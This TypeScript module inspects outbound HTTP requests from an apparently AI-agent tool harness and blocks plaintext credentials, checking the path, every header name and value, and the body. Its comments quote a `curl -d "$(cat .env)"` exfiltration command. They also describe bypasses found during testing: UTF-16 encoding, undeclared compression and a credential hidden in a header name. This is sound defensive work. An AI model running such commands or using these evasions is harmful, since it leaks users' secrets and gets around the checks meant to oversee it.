// Raw-plaintext egress inspection (#379).
//
// The proxy was a TOKEN boundary, not an EGRESS boundary: rewrite() only ever substituted
// `ZNXR_[0-9a-f]{24}`, and a recognized credential sitting in a path, header or body in
// PLAINTEXT was forwarded verbatim. That is the whole `curl -d "$(cat .env)" https://…` class:
// the PreToolUse hook sees `$(cat .env)`, the shell produces the credential afterwards, and
// nothing downstream looked for it.
//
// This module inspects what is actually about to leave — request line, every header name and
// value, and the body — BEFORE rewrite() runs. Scanning after rewrite would be wrong in the
// other direction: a resolved token legitimately puts plaintext on the wire, and flagging
// Zenux's own authorized resolution would make the boundary refuse the thing it exists to
// permit.
//
// It reuses lib/patterns.findSecrets rather than adding a second detector, so the proxy and the
// hook can never drift into disagreeing about what a credential is.
//
// PORTED FROM THE 0.4.x LINE (26eedfc), with one deliberate difference. That version consults a
// provider ALLOWLIST (egressHostsFor/hostAllowedForType) and a broker-custody predicate
// (requiresBroker); 0.3.x has neither — no broker exists here, and patterns.ts carries a single
// optional canonical `host` per detector (#54) instead of a host set. rawEgressVerdict below is
// rebuilt on that primitive. Everything else is the 0.4.x logic, including the two evasions
// round 2 of #379 found (16-bit charsets, undeclared compression).
import { DETECTORS, findSecrets, maskSecret } from './patterns'

// A finding never carries the credential. `preview` is lib/patterns.maskSecret (first4+last4,
// and only when enough stays hidden); `secretLength` is recorded separately so it is never
// inferred from a fixed-width dot run.
export interface RawEgressFinding {
  type: string
  preview: string
  secretLength: number
  where: string     // 'path' | 'header:authorization' | 'body'
  view: string      // which decoding exposed it: 'raw' | 'percent' | 'json' | 'gzip?' | …
  reason: string    // why it is refused, in words a developer can act on
}

export interface EgressScanResult {
  findings: RawEgressFinding[]
  // Non-null when the inspection itself could not be completed. The caller must FAIL CLOSED on
  // this: "we could not look" and "we looked and it was clean" are different answers, and
  // conflating them is the fail-open shape this boundary exists to remove.
  scanError: string | null
}

// The canonical provider host for a credential type, or null when the type has more than one
// (AWS, GitHub, Google, GitLab, npm) or none. This is the SAME field the hook uses to bind a
// token's default egress host (#54), so plaintext and token policy cannot disagree about where
// a credential of a given type is allowed to go.
const CANONICAL_HOST = new Map<string, string>(
  DETECTORS.filter(d => d.host).map(d => [d.type, d.host as string]),
)

export function canonicalHostFor(type: string): string | null {
  return CANONICAL_HOST.get(type) || null
}

// ── destination policy for raw plaintext ────────────────────────────────────────────────
// Ordered most-categorical first. Every branch returns the developer-facing reason, because a
// block the user cannot act on gets disabled, and a disabled control protects nothing.
//
// The governing idea: plaintext can never be treated MORE leniently than the equivalent token.
// rewrite() refuses a private key at every host, withholds on a cleartext hop, and withholds
// when the token's bound host is not the destination. Each of those has a branch here.
export function rawEgressVerdict(
  type: string,
  host: string,
  secure: boolean,
): { block: boolean; reason: string } {
  // Parity with rewrite()'s #68 rule: a private key riding in an outbound HTTP request is
  // exfiltration, never authentication. The token path refuses it at every host.
  if (/^Private Key/.test(type)) {
    return { block: true, reason: 'a private key in an outbound HTTP request is exfiltration, never authentication' }
  }
  // Parity with rewrite()'s #65 rule: never put a recognized credential on a cleartext hop,
  // whoever it is addressed to.
  if (!secure) {
    return { block: true, reason: 'a recognized credential cannot be released over a cleartext http hop' }
  }
  const canonical = canonicalHostFor(type)
  // No canonical provider means no destination can be authorized for this type. A token with
  // no host is refused too (#452, #95). Plaintext has no vault record, so it cannot be released
  // on the hope that some host is the right one. It stays inside the boundary.
  if (!canonical) {
    return {
      block: true,
      reason: 'this credential type has no single knowable provider, so no destination can be authorized for it in plaintext',
    }
  }
  if (host !== canonical) {
    return { block: true, reason: `this destination is not the provider host for ${type} (${canonical})` }
  }
  // Plaintext of a type whose provider IS this destination, over TLS. A token bound to this
  // host would resolve here, so refusing it would block legitimate use to no benefit: the
  // provider already holds this credential. Requirement: do not silently block normal traffic.
  return { block: false, reason: '' }
}

// ── decoding views ──────────────────────────────────────────────────────────────────────
// A credential can reach the wire wearing an encoding the raw byte scan does not match:
// percent-encoded in a query string or form body, or \u-escaped inside JSON. findSecrets
// already decodes base64/hex/nested and strips invisible characters; these views cover the
// transport-level escapes it does not.
//
// Each view is attempted only when its marker byte is present, so ordinary traffic pays one
// indexOf and stops. A view that throws is skipped — it is a decoding guess, not evidence, and
// a malformed escape is not a scan failure.
type View = { name: string; text: string }

const MAX_VIEW_BYTES = 20 << 20

function views(text: string): View[] {
  const out: View[] = [{ name: 'raw', text }]
  if (text.length > MAX_VIEW_BYTES) return out
  if (text.includes('%')) {
    try {
      const d = decodeURIComponent(text.replace(/\+/g, ' '))
      if (d !== text) out.push({ name: 'percent', text: d })
    } catch {
      // A partial percent-decode still exposes a credential that a full decode would choke on,
      // so fall back to decoding each escape independently rather than giving up on the view.
      try {
        const d = text.replace(/%[0-9a-fA-F]{2}/g, s => {
          try { return decodeURIComponent(s) } catch { return s }
        })
        if (d !== text) out.push({ name: 'percent', text: d })
      } catch { /* view unavailable; the raw view still ran */ }
    }
  }
  if (text.includes('\\')) {
    try {
      const d = text
        .replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
        .replace(/\\([/"'\\])/g, '$1')
      if (d !== text) out.push({ name: 'json', text: d })
    } catch { /* view unavailable */ }
  }
  return out
}

// Scan one request part across every view. `seen` de-duplicates by type+value across views and
// parts, so one credential in a percent-encoded body is one finding, not three.
function scanPart(
  text: string,
  where: string,
  host: string,
  secure: boolean,
  seen: Set<string>,
  out: RawEgressFinding[],
  viewPrefix = '',
): void {
  if (!text) return
  for (const v of views(text)) {
    for (const m of findSecrets(v.text)) {
      const verdict = rawEgressVerdict(m.type, host, secure)
      if (!verdict.block) continue
      const key = `${m.type}\u0000${m.value}`
      if (seen.has(key)) continue
      seen.add(key)
      out.push({
        type: m.type,
        preview: maskSecret(m.value),
        secretLength: m.value.length,
        where,
        view: viewPrefix ? `${viewPrefix}+${v.name}` : v.name,
        reason: verdict.reason,
      })
    }
  }
}

// ── byte-level views of a body ──────────────────────────────────────────────────────────
// views() above works on text. It cannot help when the BYTES are not UTF-8 in the first place,
// and that is a real bypass, not a theoretical one: a UTF-16LE body renders every ASCII
// character as `X\0`, so toString('utf8') yields `s\0k\0-\0a\0n\0t\0…` and the detector matches
// nothing — while the destination, reading the charset it was told, recovers the credential
// intact. Round 2 of #379 got a live credential out of the 0.4.x boundary exactly this way.
//
// Same argument for a body compressed with no Content-Encoding header to declare it. The header
// is a courtesy from the client; a client trying to exfiltrate will not send it, and the
// destination can decompress regardless. So the magic bytes are sniffed rather than trusted.
//
// Every view is bounded and best-effort: a view that throws is dropped, because a decoding
// guess that fails is not evidence of anything. What is NOT best-effort is the header-declared
// path — see decodeBodyForScan, which fails closed.
// Does this buffer look like 16-bit-encoded text? Samples the head rather than the whole body:
// the answer is a property of the encoding, so a sample settles it.
function looksLike16Bit(buf: Buffer): boolean {
  const n = Math.min(buf.length, 4096)
  if (n < 4) return false
  let evenNul = 0, oddNul = 0
  for (let i = 0; i < n; i++) {
    if (buf[i] === 0) { if (i % 2 === 0) evenNul++; else oddNul++ }
  }
  const half = n / 2
  // A third of one parity being NUL is far above random binary (~0.4%) and far below the ~100%
  // a pure-ASCII UTF-16 run produces, so it tolerates mixed content without admitting noise.
  return evenNul / half >= 0.33 || oddNul / half >= 0.33
}

function bodyViews(buf: Buffer, depth = 0): View[] {
  const out: View[] = [{ name: 'raw', text: buf.toString('utf8') }]
  if (!buf.length || buf.length > MAX_VIEW_BYTES) return out
  // 16-bit charsets. Gated on the SIGNATURE of 16-bit text, not merely on a NUL being present:
  // UTF-16 ASCII puts a NUL at every other position, while random binary has roughly one NUL in
  // 256 spread evenly. Testing `buf.includes(0)` ran both extra views over every compressed
  // upload, image and archive — measured at 1017 ms for a 1 MB random body against 112 ms for
  // 1 MB of text. Detection is unchanged: a genuine UTF-16LE/BE credential still trips the
  // signature (its NULs ARE the pattern), which daemon/test/raw-egress-boundary.ts pins.
  if (looksLike16Bit(buf)) {
    try { out.push({ name: 'utf16le', text: buf.toString('utf16le') }) } catch { /* view unavailable */ }
    try {
      const swapped = Buffer.from(buf.subarray(0, buf.length - (buf.length % 2)))
      swapped.swap16()
      out.push({ name: 'utf16be', text: swapped.toString('utf16le') })
    } catch { /* odd length or unswappable */ }
  }
  // Undeclared compression, one layer only — enough to see through a body the client chose not
  // to label, without turning the scanner into an unbounded decompressor.
  if (depth === 0) {
    // eslint-disable-next-line @typescript-eslint/no-var-requires
    const zlib = require('zlib') as typeof import('zlib')
    const opts = { maxOutputLength: MAX_VIEW_BYTES }
    const sniff: Array<[string, () => Buffer]> = []
    if (buf.length > 2 && buf[0] === 0x1f && buf[1] === 0x8b) sniff.push(['gzip?', () => zlib.gunzipSync(buf, opts)])
    else if (buf.length > 2 && buf[0] === 0x78) sniff.push(['zlib?', () => zlib.inflateSync(buf, opts)])
    for (const [name, fn] of sniff) {
      try {
        for (const v of bodyViews(fn(), depth + 1)) {
          out.push({ name: v.name === 'raw' ? name : `${name}+${v.name}`, text: v.text })
        }
      } catch { /* not actually compressed, or past the budget — the raw view still ran */ }
    }
  }
  return out
}

// Scan a body buffer across every byte-level view, and each of those across every text view.
function scanBuffer(
  buf: Buffer, where: string, host: string, secure: boolean,
  seen: Set<string>, out: RawEgressFinding[], viewPrefix = '',
): void {
  for (const bv of bodyViews(buf)) {
    const prefix = bv.name === 'raw'
      ? viewPrefix
      : (viewPrefix ? `${viewPrefix}+${bv.name}` : bv.name)
    scanPart(bv.text, where, host, secure, seen, out, prefix)
  }
}

export interface EgressRequest {
  url: string
  headers: Record<string, string | string[] | undefined>
  body: Buffer
  host: string
  secure: boolean
  // Already-decompressed body, when the caller could decode a Content-Encoding. Supplied
  // separately so the compressed bytes are ALSO scanned (a credential can sit in a non-encoded
  // multipart part of the same request).
  decoded?: { buf: Buffer; encoding: string } | null
}

export function inspectEgress(req: EgressRequest): EgressScanResult {
  const findings: RawEgressFinding[] = []
  const seen = new Set<string>()
  try {
    scanPart(req.url || '', 'path', req.host, req.secure, seen, findings)

    for (const [name, value] of Object.entries(req.headers)) {
      if (value == null) continue
      // The header NAME is scanned too: `-H "sk-ant-…: x"` is a legal, if odd, way to put a
      // credential on the wire, and a boundary that only reads values has a hole with a shape.
      scanPart(name, `header:${name}`, req.host, req.secure, seen, findings)
      const parts = Array.isArray(value) ? value : [value]
      for (const v of parts) scanPart(String(v), `header:${name}`, req.host, req.secure, seen, findings)
    }

    if (req.body.length) scanBuffer(req.body, 'body', req.host, req.secure, seen, findings)
    if (req.decoded) {
      scanBuffer(req.decoded.buf, 'body', req.host, req.secure, seen, findings, req.decoded.encoding)
    }
  } catch (err) {
    // A detector or decoder fault makes the answer UNKNOWN, and unknown must not read as clean.
    return { findings, scanError: (err as Error)?.name || 'egress scan failed' }
  }
  return { findings, scanError: null }
}

// Human-readable refusal for the client. Names the type, the destination and the location so a
// developer can find and fix the call — and never the value, not even partially: `preview` goes
// to the audit record, which is 0600, not to a response body a remote error handler could log.
export function refusalMessage(findings: RawEgressFinding[], host: string): string {
  const lines = findings.map(f => `  - ${f.type} in ${f.where} (${f.view}): ${f.reason}`)
  return '[znxr-proxy] blocked: this request carries a recognized credential in plaintext, '
    + `so it was not released to ${host}.\n${lines.join('\n')}\n`
    + 'The credential reached the network layer without passing Zenux custody — it was most '
    + 'likely produced during execution (a shell expansion, a file read, a subprocess) after '
    + 'the pre-tool scan had already run. Let Zenux vault it and send its ZNXR_ token instead, '
    + 'or address the request to the credential\'s own provider over https.\n'
}

// ── Content-Encoding ────────────────────────────────────────────────────────────────────
// A compressed body is opaque to a byte scan, so "we could not decompress it" must resolve to a
// refusal, never to a pass. Three outcomes only:
//   { buf }         decoded, scan it
//   { buf: null }   nothing to decode (absent/identity encoding) — scan the raw bytes alone
//   { error }       claimed an encoding we could not expand => UNKNOWN => the caller blocks
//
// The output cap is what stops a decompression bomb from becoming either a memory kill or — far
// worse — a body so large the scan is skipped and the request forwarded anyway.
export const MAX_DECODE_BYTES = MAX_VIEW_BYTES

export function decodeBodyForScan(
  encoding: string | undefined,
  body: Buffer,
): { buf: Buffer | null; encoding: string; error?: string } {
  const enc = (encoding || '').trim().toLowerCase()
  if (!enc || enc === 'identity' || !body.length) return { buf: null, encoding: 'identity' }
  // eslint-disable-next-line @typescript-eslint/no-var-requires
  const zlib = require('zlib') as typeof import('zlib')
  const opts = { maxOutputLength: MAX_DECODE_BYTES }
  // A comma list applies right-to-left. Only single-layer encodings are expanded; a stacked
  // encoding is refused rather than half-expanded and declared clean.
  const layers = enc.split(',').map(s => s.trim()).filter(Boolean)
  if (layers.length !== 1) {
    return { buf: null, encoding: enc, error: `stacked Content-Encoding (${enc}) cannot be inspected` }
  }
  try {
    switch (layers[0]) {
      case 'gzip':
      case 'x-gzip':
        return { buf: zlib.gunzipSync(body, opts), encoding: 'gzip' }
      case 'deflate':
        try { return { buf: zlib.inflateSync(body, opts), encoding: 'deflate' } }
        catch { return { buf: zlib.inflateRawSync(body, opts), encoding: 'deflate' } }
      case 'br':
        return { buf: zlib.brotliDecompressSync(body, opts), encoding: 'br' }
      default:
        return { buf: null, encoding: enc, error: `unsupported Content-Encoding (${enc}) cannot be inspected` }
    }
  } catch (err) {
    const name = (err as NodeJS.ErrnoException)?.code === 'ERR_BUFFER_TOO_LARGE'
      ? `body expands past the ${MAX_DECODE_BYTES >> 20} MB inspection budget`
      : `body is not valid ${layers[0]}`
    return { buf: null, encoding: enc, error: name }
  }
}
